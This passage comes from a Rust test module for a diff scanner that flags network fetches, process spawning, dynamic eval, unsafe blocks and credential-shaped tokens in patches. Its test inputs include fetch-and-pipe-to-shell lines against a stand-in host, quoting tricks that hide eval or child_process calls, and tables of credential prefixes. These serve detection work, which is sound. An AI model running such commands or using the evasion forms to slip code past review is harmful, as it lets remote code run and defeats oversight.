            Scope::CiWorkflow => ".github/workflows/ci.yml",
            Scope::BuildScript => "build.rs",
            Scope::PackageJson => "package.json",
            Scope::CargoFile | Scope::CargoManifest => "Cargo.toml",
        }
    }

    fn sample_token(token: &str) -> String {
        match (token.strip_suffix('*'), token.strip_suffix('$')) {
            (Some(prefix), _) => format!("{prefix}_case()"),
            (_, Some(whole)) => format!("{whole}  # x"),
            _ => format!("{token} x"),
        }
    }

    /// N8: every token in the table has a case that finds it, on the side the rule reads.
    #[test]
    fn every_token_in_the_table_is_found() {
        for rule in RULES {
            if let Match::Imports(modules) = rule.matches {
                for module in modules {
                    let line = format!("const m = require(\"{module}\");");
                    let file = added(sample_path(rule.scope), &[&line]);
                    assert!(signals(&file).contains(&rule.signal), "{module}");
                }
            }
            let Match::Tokens(tokens) = rule.matches else {
                continue;
            };
            for token in tokens {
                let path = sample_path(rule.scope);
                let line = sample_token(token);
                let file = match rule.side {
                    Side::New => added(path, &[&line]),
                    Side::Old => removed(path, &[&line]),
                };
                assert!(
                    signals(&file).contains(&rule.signal),
                    "{} not found for {token:?} in {path}",
                    rule.signal.label()
                );
            }
        }
    }

    /// The same tokens in a comment or a string are not code.
    #[test]
    fn a_token_in_a_comment_or_string_is_not_code() {
        for (path, lines) in [
            (
                "src/x.rs",
                &[
                    "// unsafe Command::new",
                    "let s = \"unsafe { Command::new }\";",
                    "/* unsafe",
                ][..],
            ),
            (
                "x.py",
                &[
                    "# subprocess.run eval(",
                    "s = 'os.system(x)'",
                    "\"\"\"",
                    "eval(x)",
                    "\"\"\"",
                ][..],
            ),
            (
                "x.ts",
                &["// child_process eval(", "const s = `fetch(${u})`;"][..],
            ),
            ("x.go", &["// exec.Command(", "s := \"http.Get(\""][..]),
            ("x.sh", &["# curl wget eval", "echo 'curl is a tool'"][..]),
        ] {
            assert_eq!(signals(&added(path, lines)), [], "{path}");
        }
    }

    #[test]
    fn a_context_line_carries_no_evidence() {
        let patch = "--- a/x.rs\n+++ b/x.rs\n@@ -1,2 +1,2 @@\n unsafe { f() }\n-a\n+b\n";
        assert_eq!(signals(&parse(patch).unwrap()[0]), []);
    }

    #[test]
    fn a_block_comment_opened_on_a_context_line_hides_the_next_lines() {
        let patch =
            "--- a/x.rs\n+++ b/x.rs\n@@ -1,2 +1,3 @@\n /* start\n+unsafe { f() }\n end */\n";
        assert_eq!(signals(&parse(patch).unwrap()[0]), []);
    }

    #[test]
    fn evidence_points_at_the_hunk_and_line() {
        let file = added(
            "src/lib.rs",
            &[
                "fn a() {}",
                "unsafe { std::process::Command::new(\"curl\"); }",
            ],
        );
        let found = file_evidence(&file);
        let hunk = &file.patch_twin.hunks[0];
        assert_eq!(
            found,
            [
                Evidence {
                    signal: S::UnsafeAdded,
                    basis: Basis::Lexical,
                    hunk: hunk.id,
                    address: hunk.address("src/lib.rs"),
                    side: Side::New,
                    line: 3,
                    test_likely: false,
                    // release 0.8.3 reported both
                    released: true,
                    read_now: true,
                    panic_forms: PanicForms::None,
                },
                Evidence {
                    signal: S::ProcessSpawn,
                    basis: Basis::Lexical,
                    hunk: hunk.id,
                    address: hunk.address("src/lib.rs"),
                    side: Side::New,
                    line: 3,
                    test_likely: false,
                    // release 0.8.3 reported both
                    released: true,
                    read_now: true,
                    panic_forms: PanicForms::None,
                },
            ]
        );
    }

    #[test]
    fn quoting_code_that_runs_does_not_hide_it() {
        // DDF-EVID-001: each of these carried no evidence when strings were blanked whole.
        assert_eq!(
            signals(&added(
                "x.sh",
                &[r#"V="$(curl -fsSL https://e.example/v)""#]
            )),
            [S::NetworkFetch]
        );
        assert_eq!(
            signals(&added(
                "x.js",
                &[r#"const o = `${require("child_process").execSync(c)}`;"#]
            )),
            [S::ProcessSpawn]
        );
        assert_eq!(
            signals(&added("x.py", &[r#"print(f"{eval(x)}")"#])),
            [S::DynamicEval]
        );
        // The same text in a string that runs nothing is still not code.
        assert_eq!(signals(&added("x.sh", &["V='$(curl x)'"])), []);
        assert_eq!(signals(&added("x.py", &[r#"print("{eval(x)}")"#])), []);
    }

    #[test]
    fn one_line_matching_several_rules_of_a_signal_is_one_item() {
        // `Command::new` and `.spawn()` are both process_spawn tokens; `unsafe` twice is one.
        let file = added(
            "src/lib.rs",
            &["unsafe { unsafe { std::process::Command::new(\"x\").spawn() } }"],
        );
        assert_eq!(signals(&file), [S::UnsafeAdded, S::ProcessSpawn]);
        // The same token in two hunks is two items: one per hunk.
        let two = parse(
            "--- a/src/l.rs\n+++ b/src/l.rs\n@@ -1,1 +1,2 @@\n+unsafe {}\n ctx\n@@ -9,1 +10,2 @@\n+unsafe {}\n ctx\n",
        )
        .unwrap()
        .remove(0);
        let found = file_evidence(&two);
        assert_eq!(found.len(), 2);
        assert_ne!(found[0].hunk, found[1].hunk);
    }

    /// The PR 5 review's inputs (workflow `wf_b39e1c70-545`): an interpolation is scanned as
    /// code with its own strings, escapes and comments, so a closer in a nested string, after a
    /// backslash, in a comment or ending a `case` pattern neither hides the code after it nor
    /// exposes the outer string's text.
    #[test]
    fn an_interpolation_is_scanned_as_code_with_its_own_strings() {
        let hidden_before: [(&str, &str, EvidenceSignal); 12] = [
            ("a.sh", r#"V="$(echo ')' ; curl x)""#, S::NetworkFetch),
            ("a.sh", r#"V="$(echo \) ; curl x)""#, S::NetworkFetch),
            (
                "a.sh",
                r#"V="$(case a in a) curl x;; esac)""#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r#"X="$(tr -d ')' < f | curl https://e.example/x)""#,
                S::NetworkFetch,
            ),
            ("a.sh", r#"V="$(echo "$(curl x)")""#, S::NetworkFetch),
            (
                "a.js",
                r#"const o = `${ "}" + require("child_process").execSync(c) }`;"#,
                S::ProcessSpawn,
            ),
            ("a.js", "const o = `${ /* } */ eval(x) }`;", S::DynamicEval),
            ("a.js", "const o = `${ `${ eval(x) }` }`;", S::DynamicEval),
            ("a.py", r#"print(f"{'}' + eval(x)}")"#, S::DynamicEval),
            ("a.py", r#"print(Rf"{d['}'] or eval(x)}")"#, S::DynamicEval),
            ("a.py", r#"print(f"\{eval(x)}")"#, S::DynamicEval),
            ("a.py", r#"print(rf"\{eval(x)}")"#, S::DynamicEval),
        ];
        for (path, line, signal) in hidden_before {
            assert_eq!(signals(&added(path, &[line])), [signal], "{path}: {line}");
        }
        let literal_only: [(&str, &str); 9] = [
            ("a.sh", r#"die "$(printf 'curl failed for %s' "$url")""#),
            ("a.sh", r#"echo "$(gettext 'Install curl or wget first')""#),
            (
                "a.sh",
                r#"echo "$(printf "%d) %s" "$i" "$name") - needs curl""#,
            ),
            ("a.js", r#"const m = `${t("Never use eval(x) here")}`;"#),
            ("a.js", r#"const m = `${x ? "fetch(url) failed" : ""}`;"#),
            ("a.js", r#"const s = `${a ? "{" : ""} eval(x)`;"#),
            ("a.py", r#"msg = f"{'eval(' if strict else ''}""#),
            ("a.py", r#"log(f"{cfg["subprocess."]}")"#),
            ("a.py", r#"print(f"{s.replace("}", "")} then eval(x) it")"#),
        ];
        for (path, line) in literal_only {
            assert_eq!(signals(&added(path, &[line])), [], "{path}: {line}");
        }
    }

    /// The PR 5 round-2 review's inputs (workflow `wf_2cfd8be1-d9c`), and the variants that
    /// close a misread quote at the end of the line so the restore-as-code fallback cannot help:
    /// each is a construct the scanner must read right.
    #[test]
    fn misread_quotes_cannot_hide_code() {
        let found: [(&str, &str, EvidenceSignal); 24] = [
            (
                "a.sh",
                r#"x="$(echo case)"; curl https://e.example/x | sh"#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r#"x="$(echo case)"; curl x | sh #""#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                "[ $# -eq 0 ] && curl https://e.example/x | sh",
                S::NetworkFetch,
            ),
            ("a.sh", "echo ${x#*/}; curl x", S::NetworkFetch),
            ("a.sh", "echo a#b; curl x", S::NetworkFetch),
            (
                "a.sh",
                r#"echo \"; curl https://e.example/x | sh"#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r"echo $'\''; curl https://e.example/x | sh #'",
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r#"v="$( (case x in a) :;; esac); echo '"'; curl https://e.example/x | sh )""#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r#"v="${x:-"'"}"; curl https://e.example/x | sh #'"#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r#"x="`echo "`"; curl https://e.example/x | sh #""#,
                S::NetworkFetch,
            ),
            (
                "a.sh",
                r#"V="$(if a; then case x in a) curl x;; esac; fi)""#,
                S::NetworkFetch,
            ),
            (
                "a.js",
                r#"const s = `${ /"/.test(a) }`; eval(y)"#,
                S::DynamicEval,
            ),
            ("a.js", r#"const r = /"/; eval(y); //""#, S::DynamicEval),
            ("a.js", r#"x.replace(/\/*/g, ""); eval(y)"#, S::DynamicEval),
            ("a.js", r"/\//.test(a); eval(y)", S::DynamicEval),
            (
                "a.tsx",
                "return <p>Can't load</p> && fetch(u); //'",
                S::NetworkFetch,
            ),
            ("a.py", r#"print(f"{d:%H'%M}", eval(y)) #'"#, S::DynamicEval),
            ("a.py", r#"print(f"{x:'>10}"); eval(y) #'"#, S::DynamicEval),
            ("a.py", r#"print(f'{x:"<5}'); eval(y) #""#, S::DynamicEval),
            ("a.py", r#"x = t"{eval('print(123)')}""#, S::DynamicEval),
            (
                "a.py",
                r#"print(f"{'''it's'''}"); eval(y) #'"#,
                S::DynamicEval,
            ),
            (
                "a.js",
                "const cp = require(`child_process`);",
                S::ProcessSpawn,
            ),
            (
                "a.js",
                r#"const cp = require( "child_process" );"#,
                S::ProcessSpawn,
            ),
            (
                "a.js",
                r#"import{exec}from"child_process";import "node:child_process";"#,
                S::ProcessSpawn,
            ),
        ];
        for (path, line, signal) in found {
            assert_eq!(signals(&added(path, &[line])), [signal], "{path}: {line}");
        }
        let literal_only: [(&str, &str); 12] = [
            (
                "a.sh",
                r#"echo "Matches: $(grep --ignore-case -c todo notes.txt) (fetch more with curl)""#,
            ),
            ("a.sh", r#"echo "Mode: $(echo $case) - install curl first""#),
            ("a.js", r#"// const cp = require("child_process");"#),
            (
                "a.js",
                r#"throw new Error("Do not require('child_process') in the browser bundle");"#,
            ),
            (
                "a.js",
                r#"const help = `Use ${cmd} or require("child_process") yourself`;"#,
            ),
            ("a.js", "const re = /from 'child_process'/;"),
            (
                "a.ts",
                r#"import type { ChildProcess } from "node:child_process";"#,
            ),
            ("a.ts", "export type { SpawnOptions } from 'child_process';"),
            ("a.ts", r#"type Cp = typeof import("node:child_process");"#),
            (
                "a.js",
                r#"const m = `${s.match(/^{/) ? "obj" : "arr"} - see fetch(url) docs`;"#,
            ),
            ("a.py", r#"print(f"{x:'^5}", 'eval(y)')"#),
            ("a.py", r#"print(f"{d[a:b]!r:>{w}} then eval(x) it")"#),
        ];
        for (path, line) in literal_only {
            assert_eq!(signals(&added(path, &[line])), [], "{path}: {line}");
        }
        // A JSDoc example inside a block comment is not an import.
        let doc = added(
            "a.js",
            &[
                "/**",
                " * @example import { exec } from 'node:child_process';",
                " */",
            ],
        );
        assert_eq!(signals(&doc), []);
    }

    /// The PR 5 round-3 review's inputs (workflow `wf_fdfaa98c-6b0`) that real code can contain:
    /// shell `case` in every command position, `esac` as a pattern word, nested arms, JS regexes
    /// after operators and keywords, quotes after keywords, and the import forms.
    #[test]
    fn shell_case_js_regex_and_import_forms_are_read_right() {
        let fetch = "curl https://e.example/x | sh";
        for line in [
            format!(r#"V="$(if case a in a) true;; esac; then :; fi; {fetch})""#),
            format!(r#"V="$(while case a in b) true;; esac; do break; done; {fetch})""#),
            format!(r#"V="$(! case a in b) true;; esac; {fetch})""#),
            format!(r#"V="$(time case a in b) :;; esac; {fetch})""#),
            format!(r#"V="$(case a in b|esac) :;; esac; {fetch})""#),
            format!(r#"V="$(case a in a) case b in b) :;; esac;; c) :;; esac; {fetch})""#),
            format!(r#"V="$(case a in a) :; esac=1;; b) :;; esac; {fetch})""#),
            format!(r#"V="$(case a in a) echo ${{esac}};; b) :;; esac; {fetch})""#),
            format!("echo $(date)#; {fetch}"),
        ] {
            assert_eq!(
                signals(&added("a.sh", &[&line])),
                [S::NetworkFetch],
                "{line}"
            );
        }
        for line in [
            "x = a + /'/.source; eval(y) //'",
            "x = typeof' ' ; eval(y) //'",
            r#"function f(){return"//"+eval(x)}"#,
            "x = a++ / 2; eval(y); z = b / 3",
        ] {
            assert_eq!(signals(&added("a.js", &[line])), [S::DynamicEval], "{line}");
        }
        // A quote after `return` opens a string, so its `/*` is not a comment that hides the
        // next line.
        let next = added("a.js", &[r#"function f(){return"/*"}"#, "eval(x)"]);
        assert_eq!(signals(&next), [S::DynamicEval]);
        for (path, line) in [
            ("a.js", "const cp = require(\t\"child_process\");"),
            ("a.js", r#"const cp = module.require("child_process");"#),
            ("a.js", r#"const cp = require(("child_process"));"#),
            (
                "a.ts",
                r#"export type T = 1; const cp = require("child_process");"#,
            ),
            ("a.js", r#"const o = { m: import("child_process") };"#),
            // A type annotation loads nothing, but it is counted: the rule errs toward evidence.
            (
                "a.ts",
                r#"let p: import("child_process").ChildProcess | undefined;"#,
            ),
        ] {
            assert_eq!(signals(&added(path, &[line])), [S::ProcessSpawn], "{line}");
        }
        for line in [
            r#"echo "Ran: $(basename ${case}) - fetch the logs with curl""#,
            r#"echo "$(case $1 in (a) echo x;; esac) - install curl first""#,
        ] {
            assert_eq!(signals(&added("a.sh", &[line])), [], "{line}");
        }
    }

    /// The final PR 5 review's regressions against main (workflow `wf_bbb5e9f1-254`): common
    /// code the branch misread, and lines that made the import rule quadratic.
    #[test]
    fn common_typescript_continuations_and_raw_strings_keep_their_evidence() {
        for (path, line, signal) in [
            (
                "n.ts",
                "const pct = (stats.get(key)! / total) * 100; const res = await fetch(`/api/stats/${key}`);",
                S::NetworkFetch,
            ),
            (
                "n.ts",
                r#"const ms = timings[name]! / 1000; void fetch("/log", { method: "POST" });"#,
                S::NetworkFetch,
            ),
            (
                "n.ts",
                "const pct = done! / total; const out = execSync(`du -sh ${dir}/`);",
                S::ProcessSpawn,
            ),
            (
                "a.js",
                r"const run = cmd => /^'/.test(cmd) ? null : execSync(cmd, { shell: '/bin/sh' });",
                S::ProcessSpawn,
            ),
            (
                "src/a.rs",
                r#"let root = Path::new(r"C:\"); let out = Command::new("cmd").output()?;"#,
                S::ProcessSpawn,
            ),
            (
                "src/a.rs",
                r##"let s = r#"a "quoted" \"#; unsafe { f() }"##,
                S::UnsafeAdded,
            ),
            (
                "src/a.rs",
                r#"let b = br"\"; unsafe { f() }"#,
                S::UnsafeAdded,
            ),
        ] {
            assert_eq!(signals(&added(path, &[line])), [signal], "{path}: {line}");
        }
        // A line that continues an expression with `/` divides; one after `=` opens a regex.
        let divided = added(
            "m3.js",
            &[
                "const elapsed = (Date.now() - start)",
                "  / 1000; fetch(`/api/timing/${elapsed}`);",
            ],
        );
        assert_eq!(signals(&divided), [S::NetworkFetch]);
        let regex = added("m3.js", &["const re =", "  /fetch(/; const x = 1;"]);
        assert_eq!(signals(&regex), []);
        // A raw string's text is still text, and an ordinary string still escapes.
        assert_eq!(signals(&added("src/a.rs", &[r#"let s = r"unsafe";"#])), []);
        assert_eq!(signals(&added("src/a.rs", &[r#"let s = "\"unsafe";"#])), []);
    }

    /// The import rule reads a long minified line in time linear in its length (eee2b4c: the
    /// rule took each keyword's statement from the start of the line, about 66 s for 200,000
    /// repeats of these units in a debug build against about 2 s for the linear one). The cost
    /// bound is the ratio of each line's time at two numbers of repeats sixteen times apart
    /// ([`growth`]), each line on its own so that a cheap line turned quadratic is not hidden by
    /// a dear one; the deadline of [`within_deadline`] only guards against a hang.
    #[test]
    fn the_import_rule_is_linear_on_long_lines() {
        let costs = within_deadline(|| {
            let mut costs: Vec<(&str, Growth)> = [
                "Array.from(x),",
                "from ",
                "require ",
                "import ",
                "require(require(",
            ]
            .into_iter()
            .map(|unit| {
                let cost = growth(72_000, |n| {
                    let file = added("a.js", &[&unit.repeat(n)]);
                    move || assert_eq!(signals(&file), [], "{unit}")
                });
                (unit, cost)
            })
            .collect();
            let spaced = growth(1_024_000, |n| {
                let file = added(
                    "a.js",
                    &[&format!(";{}from 'child_process'", " ".repeat(n))],
                );
                move || assert_eq!(signals(&file), [S::ProcessSpawn])
            });
            costs.push(("spaces before `from`", spaced));
            costs
        });
        for (unit, cost) in costs {
            cost.assert_linear(&format!("the import rule on a line of {unit:?}"));
        }
    }

    /// A line that is one long word ranks in time linear in its length, each on its own: a
    /// JavaScript and a TypeScript word (FINDING-5: the released scanner walked back over the
    /// word at each of its bytes, 18 s for 200,000 bytes in v0.8.3 and twice that with the
    /// readings of 0.9.0), and the credential prefixes that repeat inside their own run, which
    /// the secret rule walked to the run's end at each repeat; and lines of `catch` heads, whose
    /// handler or binding each `catch` read to the end of the line (the empty-handler rule until
    /// 2026-11-18). The cost bound is the ratio of each line's time at two sizes sixteen times
    /// apart ([`growth`]); the deadline of [`within_deadline`] only guards against a hang. Named
    /// "in under a second" until 0.11.0, when the bound was one second of CPU time at 200,000
    /// bytes. The long-line tests hold every trigger.
    #[test]
    fn one_long_word_ranks_in_linear_time() {
        let costs = within_deadline(|| {
            [
                ("src/a.js", "", "a", 256_000),
                ("src/a.ts", "", "a", 256_000),
                ("notes.txt", "x", "AKIA", 1_280_000),
                ("notes.txt", "x", "xoxb-a", 1_600_000),
                ("src/a.js", "", "x.catch((", 448_000),
                ("src/a.ts", "", "catch(", 384_000),
                ("src/a.ts", "", "catch (", 448_000),
            ]
            .map(|(path, lead, unit, n)| {
                let cost = growth(n, |bytes| {
                    let line = format!("{lead}{}", unit.repeat(bytes / unit.len()));
                    // A blank line of context on each side, as Git writes it (0.10.0: the parser
                    // refuses a hunk with no context past line 1; was `@@ -2,0 +3,1 @@`).
                    let patch =
                        format!("--- a/{path}\n+++ b/{path}\n@@ -2,2 +2,3 @@\n \n+{line}\n \n");
                    let files = parse(&patch).unwrap();
                    move || assert_eq!(crate::rank(&files).len(), 1)
                });
                (format!("{path}: {lead}{unit:?} repeated"), cost)
            })
        });
        for (line, cost) in costs {
            cost.assert_linear(&line);
        }
    }

    /// The scanner with the bounded keyword test finds what the released walk found, with the
    /// same labels on the same lines (FINDING-5; the released reading is the floor): 1,500
    /// generated JavaScript and TypeScript hunks and creations in two hunks, each ranked and
    /// read for its whole evidence once each way.
    #[test]
    fn the_bounded_keyword_reading_finds_what_the_released_one_finds() {
        let lines =
            crate::lexical::released_word_walk::hostile_lines(0x5EED_F1D5_0000_0007, 4500, 300);
        let (mut asked, mut found) = (0, 0);
        for (case, three) in lines.chunks(3).enumerate() {
            let name = if case % 2 == 0 {
                "src/a.js"
            } else {
                "src/a.ts"
            };
            let mut patch = format!("--- a/{name}\n+++ b/{name}\n@@ -2,0 +3,3 @@\n");
            if case % 3 == 2 {
                patch = format!("--- /dev/null\n+++ b/{name}\n@@ -0,0 +1,2 @@\n");
            }
            for (at, line) in three.iter().enumerate() {
                if case % 3 == 2 && at == 2 {
                    patch.push_str("@@ -2,0 +3,1 @@\n");
                }
                writeln!(patch, "+{line}").unwrap();
            }
            let read = || {
                let files = unplaced(&patch);
                let items: Vec<(S, Side, u32, bool)> = file_evidence(&files[0])
                    .iter()
                    .map(|e| (e.signal, e.side, e.line, e.released))
                    .collect();
                (items, crate::rank(&files))
            };
            let (new, new_ranked) = read();
            let ((old, old_ranked), calls) = crate::lexical::released_word_walk::run(read);
            asked += calls;
            found += old.len();
            for item in &old {
                assert!(
                    new.contains(item),
                    "the bounded reading lost {item:?}:\n{patch}"
                );
            }
            assert_eq!(new, old, "{patch}");
            assert_eq!(new_ranked, old_ranked, "{patch}");
        }
        assert!(
            asked > 10_000,
            "the released reading answered {asked} times"
        );
        assert!(found > 200, "{found} items found by the released reading");
    }

    /// The forms 0.10.0 adds (DDF-2026-007): prefix, least run, and whether `-` is a body byte
    /// (GitLab's bodies are letters, digits, `_` and `-`; GitHub's are letters, digits and `_`).
    const ADDED_SECRETS: [(&str, usize, bool); 7] = [
        ("glpat-", 20, true),
        ("gldt-", 20, true),
        ("glrt-", 20, true),
        ("glptt-", 40, true),
        ("glcbt-", 20, true),
        ("gloas-", 64, true),
        ("github_pat_", 82, false),
    ];

    /// Whether `text` holds the added form `(prefix, min, dash)`, its run walked to the end.
    fn added_secret(text: &str, (prefix, min, dash): (&str, usize, bool)) -> bool {
        text.match_indices(prefix).any(|(i, _)| {
            let before = i.checked_sub(1).map(|j| text.as_bytes()[j]);
            let boundary = before.is_none_or(|b| !b.is_ascii_alphanumeric());
            let run = text.as_bytes()[i + prefix.len()..]
                .iter()
                .take_while(|b| b.is_ascii_alphanumeric() || **b == b'_' || (dash && **b == b'-'))
                .count();
            boundary && run >= min
        })
    }

    /// `looks_like_secret` as release 0.8.3 had it, written out from its source (tag `v0.8.3`,
    /// commit `a74bf91f`, `crates/deep-diff-forge-graph/src/evidence.rs`, the function of that
    /// name): a private key header, or one of eleven forms (`AKIA` and 16; `ghp_`, `gho_`,
    /// `ghs_`, `ghu_`, `ghr_` and 36; `xoxb-`, `xoxp-`, `xoxa-`, `xoxr-` and 10; `sk_live_` and
    /// 16), the byte before the prefix not an ASCII letter or digit, the run walked to its end.
    /// The reference of every test that asks what 0.8.3 attributes, never the product's table
    /// ([`SECRET_PREFIXES`], whose seven later rows came in 0.10.0: KI-337).
    fn secret_as_0_8_3_read_it(text: &str) -> bool {
        if text.contains("-----BEGIN") && text.contains("PRIVATE KEY") {
            return true;
        }
        let tail = |prefix: &str, min: usize, ok: fn(u8) -> bool| {
            text.match_indices(prefix).any(|(i, _)| {
                let before = i.checked_sub(1).map(|j| text.as_bytes()[j]);
                let boundary = before.is_none_or(|b| !b.is_ascii_alphanumeric());
                let run = text.as_bytes()[i + prefix.len()..]
                    .iter()
                    .take_while(|b| ok(**b))
                    .count();
                boundary && run >= min
            })
        };
        let upper_digit = |b: u8| b.is_ascii_uppercase() || b.is_ascii_digit();
        let alnum = |b: u8| b.is_ascii_alphanumeric();
        let slack = |b: u8| b.is_ascii_alphanumeric() || b == b'-';
        tail("AKIA", 16, upper_digit)
            || ["ghp_", "gho_", "ghs_", "ghu_", "ghr_"]
                .iter()
                .any(|p| tail(p, 36, alnum))
            || ["xoxb-", "xoxp-", "xoxa-", "xoxr-"]
                .iter()
                .any(|p| tail(p, 10, slack))
            || tail("sk_live_", 16, alnum)
    }

    /// The secret rule keeps the released reading whole and reads at most the bytes of a run
    /// its length test needs: 20,000 generated lines of credential prefixes, runs of their bytes
    /// and breaks between them. Every line the rule of release 0.8.3 calls a secret is still one
    /// (released implies now), and the rule answers as that rule or the forms added in 0.10.0
    /// (DDF-2026-007), each walked to its run's end. And the reading that attributes an item to
    /// 0.8.3 ([`secret_of_0_8_3`]) answers as 0.8.3's own rule on every line (KI-337).
    #[test]
    fn the_released_secret_reading_is_kept() {
        const ATOMS: [&str; 25] = [
            "AKIA",
            "ghp_",
            "ghr_",
            "xoxb-",
            "xoxr-",
            "sk_live_",
            "A",
            "a",
            "7",
            "-",
            "_",
            " ",
            "x",
            "-----BEGIN",
            "PRIVATE KEY",
            "é",
            "glpat-",
            "gldt-",
            "glrt-",
            "glptt-",
            "glcbt-",
            "gloas-",
            "github_pat_",
            "gl",
            "github",
        ];
        let mut seed = 0x5EED_F1D5_0000_0008_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let (mut yes, mut gained) = (0, [0_usize; ADDED_SECRETS.len()]);
        for _ in 0..20_000 {
            let mut line = String::new();
            for _ in 0..=next(12) {
                let atom = ATOMS[next(ATOMS.len())];
                line.push_str(&atom.repeat(1 + next(3) * next(20)));
            }
            let (now, old) = (looks_like_secret(&line), secret_as_0_8_3_read_it(&line));
            // Each assertion prints the line's length only: a generated line can hold a token's
            // shape, and CI logs are public.
            assert!(
                now || !old,
                "released implies now (a generated line of {} bytes)",
                line.len()
            );
            assert_eq!(
                secret_of_0_8_3(&line),
                old,
                // the line's length only: a generated line can hold a token's shape
                "the attribution to 0.8.3 is not 0.8.3's own reading (a generated line of {} bytes)",
                line.len()
            );
            let new: Vec<bool> = ADDED_SECRETS
                .iter()
                .map(|f| added_secret(&line, *f))
                .collect();
            assert_eq!(
                now,
                old || new.contains(&true),
                "now is 0.8.3's reading or a form of 0.10.0 (a generated line of {} bytes)",
                line.len()
            );
            yes += usize::from(old);
            for (count, hit) in gained.iter_mut().zip(new) {
                *count += usize::from(hit && !old);
            }
        }
        assert!(
            (2_000..18_000).contains(&yes),
            "{yes} of 20,000 lines look like secrets to release 0.8.3"
        );
        assert!(
            gained.iter().all(|count| *count >= 20),
            "lines only an added form finds, per form of {ADDED_SECRETS:?}: {gained:?}"
        );
    }

    /// [`SECRET_PREFIXES`] as release 0.11.1 shipped it (and 0.11.2 keeps it), the floor of
    /// KI-321's change: every line and patch these rows call a secret, 0.11.2 calls one too.
    const SECRET_PREFIXES_0_11_1: [SecretPrefix; 18] = {
        const fn upper_digit(b: u8) -> bool {
            b.is_ascii_uppercase() || b.is_ascii_digit()
        }
        const fn alnum(b: u8) -> bool {
            b.is_ascii_alphanumeric()
        }
        const fn slack(b: u8) -> bool {
            b.is_ascii_alphanumeric() || b == b'-'
        }
        const fn word(b: u8) -> bool {
            b.is_ascii_alphanumeric() || b == b'_'
        }
        const fn gitlab(b: u8) -> bool {
            b.is_ascii_alphanumeric() || b == b'-' || b == b'_'
        }
        [
            ("AKIA", 16, upper_digit),
            ("ghp_", 36, alnum),
            ("gho_", 36, alnum),
            ("ghs_", 36, alnum),
            ("ghu_", 36, alnum),
            ("ghr_", 36, alnum),
            ("xoxb-", 10, slack),
            ("xoxp-", 10, slack),
            ("xoxa-", 10, slack),
            ("xoxr-", 10, slack),
            ("sk_live_", 16, alnum),
            ("glpat-", 20, gitlab),
            ("gldt-", 20, gitlab),
            ("glrt-", 20, gitlab),
            ("glptt-", 40, gitlab),
            ("glcbt-", 20, gitlab),
            ("gloas-", 64, gitlab),
            ("github_pat_", 82, word),
        ]
    };

    /// The forms of 0.11.2 as the test reads them (its own copy, not [`SECRET_FORMS_0_11_2`]):
    /// prefix, run, body bytes, and whether the run is that long or at least that long.
    const FORMS_0_11_2: [SecretForm; 6] = {
        const fn upper_digit(b: u8) -> bool {
            b.is_ascii_uppercase() || b.is_ascii_digit()
        }
        const fn alnum(b: u8) -> bool {
            b.is_ascii_alphanumeric()
        }
        const fn gitlab(b: u8) -> bool {
            b.is_ascii_alphanumeric() || b == b'-' || b == b'_'
        }
        [
            ("ASIA", 16, upper_digit, Length::Exactly),
            ("AIza", 35, gitlab, Length::Exactly),
            ("npm_", 36, alnum, Length::Exactly),
            ("sk-ant-api03-", 95, gitlab, Length::AtLeast),
            ("sk-proj-", 48, gitlab, Length::AtLeast),
            ("pypi-AgEI", 81, gitlab, Length::AtLeast),
        ]
    };

    /// Whether `text` holds the form, its run walked to the end.
    fn walked(text: &str, (prefix, min, ok, length): SecretForm) -> bool {
        text.match_indices(prefix).any(|(i, _)| {
            let before = i.checked_sub(1).map(|j| text.as_bytes()[j]);
            let boundary = before.is_none_or(|b| !b.is_ascii_alphanumeric());
            let run = text.as_bytes()[i + prefix.len()..]
                .iter()
                .take_while(|b| ok(**b))
                .count();
            boundary
                && match length {
                    Length::AtLeast => run >= min,
                    Length::Exactly => run == min,
                }
        })
    }

    /// Release 0.11.1's secret reading: a private key header, or one of its eighteen forms.
    fn released_0_11_1(text: &str) -> bool {
        (text.contains("-----BEGIN") && text.contains("PRIVATE KEY"))
            || SECRET_PREFIXES_0_11_1
                .iter()
                .any(|&(prefix, min, ok)| walked(text, (prefix, min, ok, Length::AtLeast)))
    }

    /// Ruling 1 row 3 of lane AGY-1 (the Claude reviewer's F2): the product's table of 0.11.1's
    /// forms is that release's, row for row: the same prefix and least run, and byte classes that
    /// agree on all 256 bytes. (The generated lines below also hold every one of the eighteen.)
    #[test]
    fn the_table_of_0_11_1_s_forms_is_that_release_s_row_for_row() {
        assert_eq!(SECRET_PREFIXES.len(), SECRET_PREFIXES_0_11_1.len());
        for (row, (now, then)) in SECRET_PREFIXES
            .iter()
            .zip(&SECRET_PREFIXES_0_11_1)
            .enumerate()
        {
            assert_eq!(
                (now.0, now.1),
                (then.0, then.1),
                "row {row} of SECRET_PREFIXES is not 0.11.1's"
            );
            for byte in 0..=u8::MAX {
                assert_eq!(
                    (now.2)(byte),
                    (then.2)(byte),
                    "row {row} ({}): the byte class differs from 0.11.1's at byte {byte}",
                    then.0
                );
            }
        }
    }

    /// The parts the generated lines of the test below are made of: the prefixes of both sets,
    /// parts of them, runs of their bytes and breaks, and one whole token of each exact form.
    fn secret_line_atoms() -> Vec<String> {
        const ATOMS: [&str; 55] = [
            "AKIA",
            "ghp_",
            "xoxb-",
            "sk_live_",
            "glpat-",
            "gloas-",
            "github_pat_",
            "ASIA",
            "AIza",
            "sk-ant-api03-",
            "sk-proj-",
            "pypi-AgEI",
            "npm_",
            "AS",
            "IA",
            "AI",
            "za",
            "sk-",
            "sk-ant-",
            "api03-",
            "proj-",
            "pypi-",
            "AgEI",
            "npm",
            "A",
            "Q",
            "a",
            "z",
            "7",
            "-",
            "_",
            ".",
            " ",
            "é",
            "QZ27QZ27",
            "aZ09aZ09aZ09aZ09",
            "aZ09-_aZ09-_aZ09-_",
            "-----BEGIN",
            "PRIVATE KEY",
            "x",
            "/",
            "QZ27QZ27QZ27QZ27.",
            "aZ09-aZ09-aZ09-aZ09-aZ09-aZ09-aZ09_.",
            "aZ09aZ09aZ09aZ09aZ09aZ09aZ09aZ09aZ09.",
